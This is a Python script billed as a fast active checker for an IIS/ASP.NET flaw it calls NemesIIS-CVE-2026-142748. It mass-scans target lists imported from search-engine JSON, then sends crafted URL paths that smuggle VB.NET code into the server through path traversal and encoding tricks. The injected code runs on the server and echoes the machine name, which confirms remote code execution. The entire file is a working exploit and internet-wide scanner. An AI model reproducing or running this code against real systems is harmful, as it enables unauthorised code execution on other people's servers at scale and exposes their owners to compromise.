#!/usr/bin/env python3
"""
NemesIIS-CVE-2026-142748 — FAST active checker with dead-host skipping
1) Fast async TCP filter: skips no-response/dead targets in ~1s
2) Active VB marker check only on reachable targets
3) Numbered concise output: VULN / ALIVE
"""

import argparse
import asyncio
import concurrent.futures
import datetime
import ipaddress
import json
import os
import re
import socket
import ssl
import sys
import threading
import uuid
from dataclasses import dataclass, field
from urllib.parse import urlsplit

LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"
RCE_PREFIX = "NEMESIIS-RCE:"
TOKEN_HEADER = "X-NT"
DOTS_DEFAULT = 8
PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"
WINSXS_PREFIX = "Windows/WinSxS/"
MAX_SEGMENT = 260

SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789-._~!$'()*+,;=:@&"
)

_print_lock = threading.Lock()


def log_always(msg):
    with _print_lock:
        print(msg, flush=True)


@dataclass
class Target:
    ip: str
    port: int | None
    name: str
    base_url: str
    base_path: str = ""


@dataclass
class Result:
    ip: str
    port: int | None
    name: str
    base_url: str
    status: str = "ALIVE"         # VULN / ALIVE
    vulnerable: bool = False
    winsxs: str | None = None
    device: str | None = None
    token: str | None = None
    reason: str = ""
    details: dict = field(default_factory=dict)


def parse_ip(raw):
    if raw is None:
        return None
    if isinstance(raw, int):
        try:
            return str(ipaddress.IPv4Address(raw))
        except Exception:
            return str(raw)
    s = str(raw).strip()
    if s.isdigit() and len(s) > 5:
        try:
            v = int(s)
            if 0 <= v <= 0xFFFFFFFF:
                return str(ipaddress.IPv4Address(v))
        except Exception:
            pass
    return s or None


def clean_name(v):
    if not v:
        return ""
    return re.sub(r"\s+", " ", str(v)).strip()[:120]


def to_target(entry):
    if isinstance(entry, (str, int)):
        ip = parse_ip(entry)
        if not ip:
            raise ValueError("empty target")
        return Target(ip=ip, port=None, name=ip, base_url=f"http://{ip}")

    if not isinstance(entry, dict):
        raise ValueError(f"unsupported type: {type(entry).__name__}")

    ip = parse_ip(
        entry.get("ip_str") or entry.get("ip") or
        entry.get("host") or entry.get("target")
    )
    if not ip:
        raise ValueError("record has no IP")

    port = entry.get("port")
    if isinstance(port, str) and port.isdigit():
        port = int(port)
    elif not isinstance(port, int):
        port = None

    if "://" in ip:
        u = urlsplit(ip)
        return Target(
            ip=u.hostname or ip, port=u.port, name=u.hostname or ip,
            base_url=f"{u.scheme}://{u.netloc}", base_path=u.path or ""
        )

    ssl_flag = bool(entry.get("ssl") or entry.get("https")) or port in (443, 8443, 4443)
    scheme = "https" if ssl_flag else "http"
    base_url = f"{scheme}://{ip}:{port}" if port else f"{scheme}://{ip}"

    http_obj = entry.get("http") if isinstance(entry.get("http"), dict) else {}
    hostnames = entry.get("hostnames") or []
    domains = entry.get("domains") or []

    cands = []
    if isinstance(hostnames, list) and hostnames:
        cands.append(hostnames[0])
    if isinstance(domains, list) and domains:
        cands.append(domains[0])
    cands += [
        http_obj.get("title"), http_obj.get("host"),
        entry.get("title"), entry.get("product"),
        entry.get("org"), entry.get("isp"),
    ]

    name = None
    for c in cands:
        s = clean_name(c)
        if s:
            name = s
            break
    if not name:
        name = f"{ip}:{port}" if port else ip

    return Target(ip=ip, port=port, name=name, base_url=base_url)


def iter_json_objects(path):
    dec = json.JSONDecoder()
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        buf = ""
        while True:
            chunk = f.read(1 << 20)
            if not chunk:
                break
            buf += chunk
            while True:
                i, n = 0, len(buf)
                while i < n and buf[i] in " \t\r\n":
                    i += 1
                if i >= n:
                    buf = ""
                    break
                try:
                    obj, end = dec.raw_decode(buf, i)
                except json.JSONDecodeError:
                    buf = buf[i:]
                    break
                yield obj
                buf = buf[end:]
        rest = buf.strip()
        if rest:
            obj, _ = dec.raw_decode(rest)
            yield obj


def load_targets(path):
    raw = []
    for obj in iter_json_objects(path):
        if isinstance(obj, list):
            raw.extend(obj)
        elif isinstance(obj, dict) and isinstance(obj.get("targets"), list):
            raw.extend(obj["targets"])
        else:
            raw.append(obj)

    targets, seen = [], set()
    for e in raw:
        try:
            t = to_target(e)
        except Exception:
            continue
        k = (t.ip, t.port)
        if k not in seen:
            seen.add(k)
            targets.append(t)
    if not targets:
        raise ValueError("no valid targets")
    return targets


def load_winsxs(path):
    if not path or not os.path.isfile(path):
        return []
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        raw = f.read()

    carriers, seen = [], set()
    for line in raw.splitlines():
        s = line.split("#", 1)[0].strip().replace("\\", "/")
        if "/WinSxS/" in s:
            s = s.split("/WinSxS/", 1)[1].strip("/")
        if s and s not in seen:
            seen.add(s)
            carriers.append(s)

    def priority(c):
        p = 0
        if "arm64" in c:
            p += 20
        if "amd64" in c or "x64" in c:
            p += 1
        elif "x86" in c:
            p += 2
        if "netfx-" in c:
            p -= 3
        return p

    carriers.sort(key=priority)
    return carriers


# ================= FAST ASYNC TCP PRE-FILTER =================

async def _check_port(ip, port, timeout, sem):
    async with sem:
        try:
            fut = asyncio.open_connection(ip, port)
            reader, writer = await asyncio.wait_for(fut, timeout=timeout)
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass
            return True
        except Exception:
            return False


async def _filter_targets_async(entries, timeout, concurrency):
    sem = asyncio.Semaphore(concurrency)

    async def worker(t):
        port = t.port or (443 if t.base_url.startswith("https://") else 80)
        ok = await _check_port(t.ip, port, timeout, sem)
        return t if ok else None

    tasks = [asyncio.create_task(worker(t)) for t in entries]
    results = await asyncio.gather(*tasks)
    return [r for r in results if r is not None]


def filter_reachable(targets, connect_timeout, concurrency):
    """Fast non-blocking TCP filter; skips dead/no-response immediately."""
    return asyncio.run(
        _filter_targets_async(targets, connect_timeout, concurrency)
    )


# ================= PAYLOAD + PATH =================

def pct(text):
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append("%%%02X" % b)
    return "".join(out)


def payload_check_text():
    head = RQ + ",1)"
    body = [
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + RCE_PREFIX + RQ +
        " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")" +
        " & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
        "r.End",
    ]
    lines = [
        head, "#If P=0", "End Sub", "Shared Sub New", *body,
        "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf",
    ]
    return LS.join(lines)


def make_segment(body, nonce):
    seg = body + LS + "'" + nonce
    for bad in ("/", "?", "\\", "\r", "\n", "\x00"):
        if bad in seg:
            raise ValueError("bad char in payload")
    if len(seg) > MAX_SEGMENT:
        raise ValueError("segment too long")
    return seg


def build_path(target_rel, base_path, segment, dots=DOTS_DEFAULT):
    comps = target_rel.split("/")
    depth = 1 + dots + len(comps) + 1
    suffix = "/..." * dots + "/" + target_rel
    return (
        base_path.rstrip("/") + "/(X(A))/" + pct(segment) + suffix +
        "/" + PATHINFO_PAD + "/..?" + "\\.." * depth + PATHINFO_QUERY
    )


# ================= RAW KEEP-ALIVE HTTP =================

class RawHTTPClient:
    def __init__(self, base_url, verify_tls=False):
        u = urlsplit(base_url)
        self.scheme = u.scheme or "http"
        self.host = u.hostname
        self.port = u.port or (443 if self.scheme == "https" else 80)
        self.host_header = u.netloc
        self.verify_tls = verify_tls
        self.sock = None

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def connect(self, connect_timeout=2.0):
        self.close()
        sock = socket.create_connection((self.host, self.port), timeout=connect_timeout)
        try:
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            pass
        if self.scheme == "https":
            ctx = ssl.create_default_context()
            if not self.verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=self.host)
        self.sock = sock

    def _read_until(self, marker: bytes, timeout: float, max_bytes=32768):
        self.sock.settimeout(timeout)
        buf = b""
        while marker not in buf and len(buf) < max_bytes:
            try:
                data = self.sock.recv(4096)
            except socket.timeout:
                break
            if not data:
                break
            buf += data
        return buf

    def request(self, path, headers, read_timeout=4.0, header_timeout=2.0,
                marker_check: bytes | None = None):
        if not self.sock:
            self.connect()

        lines = [
            f"GET {path} HTTP/1.1",
            f"Host: {self.host_header}",
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept: */*",
            "Accept-Encoding: identity",
            "Connection: keep-alive",
        ]
        for k, v in headers.items():
            lines.append(f"{k}: {v}")
        self.sock.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("ascii"))

        raw = self._read_until(b"\r\n\r\n", timeout=header_timeout)
        idx = raw.find(b"\r\n\r\n")
        if idx == -1:
            found = bool(marker_check and marker_check in raw)
            self.close()
            return 0, {}, raw, found

        head_bytes, rest = raw[:idx], raw[idx + 4:]
        head_lines = head_bytes.decode("latin-1", "replace").split("\r\n")
        status = 0
        if head_lines:
            parts = head_lines[0].split(" ", 2)
            if len(parts) >= 2 and parts[1].isdigit():
                status = int(parts[1])

        rh = {}
        for h in head_lines[1:]:
            if ":" in h:
                k, v = h.split(":", 1)
                rh[k.strip().lower()] = v.strip()

        body = rest
        found = bool(marker_check and marker_check in body)
        if found:
            return status, rh, body, True

        close_after = "close" in rh.get("connection", "").lower()
        clen = rh.get("content-length")
        chunked = "chunked" in rh.get("transfer-encoding", "").lower()

        self.sock.settimeout(read_timeout)

        if clen and clen.isdigit():
            need = int(clen)
            while len(body) < need and len(body) < 32768:
                try:
                    data = self.sock.recv(min(4096, need - len(body)))
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break
        elif chunked:
            while len(body) < 32768 and not (
                b"\r\n0\r\n\r\n" in body or body.endswith(b"0\r\n\r\n")
            ):
                try:
                    data = self.sock.recv(4096)
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break
        else:
            self.sock.settimeout(0.4)
            while len(body) < 8192:
                try:
                    data = self.sock.recv(4096)
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break

        if close_after:
            self.close()
        return status, rh, body, found


# ================= ACTIVE CHECK =================

def check_target(t, carriers, timeout, verify_tls=False):
    res = Result(ip=t.ip, port=t.port, name=t.name, base_url=t.base_url)
    body_text = payload_check_text()
    client = RawHTTPClient(t.base_url, verify_tls=verify_tls)

    try:
        client.connect(connect_timeout=min(2.0, timeout))
    except Exception:
        # It was reachable in TCP filter but died/refused now -> skip fast
        res.status = "ALIVE"
        res.reason = "connection dropped"
        return res

    try:
        header_timeout = min(2.0, timeout)
        for winsxs_dir in carriers:
            nonce = uuid.uuid4().hex[:8]
            token = uuid.uuid4().hex
            try:
                segment = make_segment(body_text, nonce)
            except ValueError:
                continue

            target_rel = WINSXS_PREFIX + winsxs_dir + "/default.aspx"
            path = build_path(target_rel, t.base_path, segment)
            marker = (RCE_PREFIX + token + ":").encode("ascii")

            try:
                if not client.sock:
                    client.connect(connect_timeout=min(1.5, timeout))
                status, rh, body, found = client.request(
                    path, {TOKEN_HEADER: token},
                    read_timeout=timeout,
                    header_timeout=header_timeout,
                    marker_check=marker,
                )
            except Exception:
                # Connection broken / timeout -> don't waste 51 retries
                return res

            if found:
                text = body.decode("latin-1", "replace")
                tail = text.split(marker.decode("ascii"), 1)[1]
                hostname = re.split(r"[\s<>&\"']", tail, maxsplit=1)[0]

                res.status = "VULN"
                res.vulnerable = True
                res.winsxs = winsxs_dir
                res.device = hostname or winsxs_dir
                res.token = token
                res.reason = f"{res.device} @ {winsxs_dir}"
                return res

        res.status = "ALIVE"
        res.reason = "reachable, not vulnerable"
        return res
    finally:
        client.close()


# ================= OUTPUT =================

def write_output(path, vulnerable, total):
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)

    if path.lower().endswith(".txt"):
        with open(path, "w", encoding="utf-8") as f:
            for idx, r in enumerate(vulnerable, 1):
                target = f"{r.ip}:{r.port}" if r.port else r.ip
                f.write(f"{idx}- {r.device or r.name} | {target} | {r.winsxs}\n")
        return

    payload = {
        "tool": "nemesiis-fast-check",
        "scanned_at": datetime.datetime.now(datetime.timezone.utc)
        .strftime("%Y-%m-%dT%H:%M:%SZ"),
        "total_targets": total,
        "vulnerable_count": len(vulnerable),
        "vulnerable_devices": [
            {
                "id": idx, "ip": r.ip, "port": r.port, "name": r.name,
                "device": r.device, "winsxs": r.winsxs,
                "base_url": r.base_url, "reason": r.reason,
            }
            for idx, r in enumerate(vulnerable, 1)
        ],
    }
    with open(path, "w", encoding="utf-8") as f:
        json.dump(payload, f, indent=2, ensure_ascii=False)


# ================= MAIN =================

def main():
    p = argparse.ArgumentParser(
        description="Fast active checker for CVE-2026-142748 (skips dead hosts)"
    )
    p.add_argument("--targets", "-t", required=True)
    p.add_argument("--output", "-o", required=True)
    p.add_argument("--winsxs", default=os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "winsxs.txt"))
    p.add_argument("--threads", "-T", type=int, default=32)
    p.add_argument("--timeout", type=float, default=5.0)
    p.add_argument("--connect-timeout", type=float, default=1.0,
                   help="TCP pre-filter timeout per host (default: 1.0s)")
    p.add_argument("--filter-concurrency", type=int, default=300,
                   help="Concurrent TCP connects in pre-filter (default: 300)")
    p.add_argument("--no-filter", action="store_true",
                   help="Disable fast TCP pre-filter")
    p.add_argument("--verify-tls", action="store_true")
    args = p.parse_args()

    all_targets = load_targets(args.targets)
    carriers = load_winsxs(args.winsxs)

    if not carriers:
        log_always(f"[!] no WinSxS carriers loaded from {args.winsxs}")
        return 2

    log_always(
        f"[*] targets: {len(all_targets)} | carriers: {len(carriers)} | "
        f"threads: {args.threads} | timeout: {args.timeout}s"
    )

    # ---- Phase 1: Fast TCP filter (skip dead / no-response) ----
    if args.no_filter:
        targets = all_targets
    else:
        log_always(
            f"[*] fast TCP filter: {len(all_targets)} hosts "
            f"(timeout={args.connect_timeout}s, concurrency={args.filter_concurrency})..."
        )
        targets = filter_reachable(
            all_targets, args.connect_timeout, args.filter_concurrency
        )
        skipped = len(all_targets) - len(targets)
        log_always(
            f"[*] reachable: {len(targets)} | skipped(no response): {skipped}"
        )

    if not targets:
        log_always("[!] no reachable targets.")
        write_output(args.output, [], len(all_targets))
        return 0

    # ---- Phase 2: Active marker check only on reachable hosts ----
    vulnerable = []
    done_counter = 0
    total_alive = len(targets)

    def work(t):
        return check_target(t, carriers, args.timeout, args.verify_tls)

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [pool.submit(work, t) for t in targets]
        for fut in concurrent.futures.as_completed(futures):
            try:
                res = fut.result()
            except Exception:
                continue

            done_counter += 1
            tgt = f"{res.ip}:{res.port}" if res.port else res.ip

            if res.status == "VULN":
                vulnerable.append(res)
                log_always(
                    f"[{done_counter:>3}/{total_alive}] VULN   {tgt:<22} -> {res.reason}"
                )
            else:
                log_always(
                    f"[{done_counter:>3}/{total_alive}] ALIVE  {tgt:<22} -> {res.reason}"
                )

    vulnerable.sort(key=lambda r: (r.device or r.name or "", r.ip))
    write_output(args.output, vulnerable, len(all_targets))

    log_always("")
    log_always(f"[*] Vulnerable: {len(vulnerable)}/{len(all_targets)} "
               f"(reachable: {total_alive})")
    log_always(f"[*] Saved to  : {args.output}")
    return 0


if __name__ == "__main__":
    sys.exit(main())